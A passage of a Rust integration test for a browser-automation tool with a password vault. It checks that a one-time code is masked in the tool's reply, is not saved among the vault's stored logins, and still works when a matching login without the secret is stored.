    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted ••••••"), "{said}");

    // Nothing of it was kept in the vault.
    let (_, listed) = s.http("GET", "/api/vault/logins", None, &[]).await;
    assert_eq!(serde_json::from_str::<Value>(&listed).unwrap()["logins"], json!([]), "{listed}");

    // A login of the same account kept in the vault without the secret does not hide the manager's code.
    let kept = json!({ "site": base, "username": "ayse@example.com", "password": "Vault-Pass-3" });
    let (status, text) = s.http("POST", "/api/vault/logins", Some(&kept.to_string()), &[]).await;
    assert_eq!(status, 200, "{text}");
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/code") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted ••••••"), "{said}");
    s.shutdown().await;
}
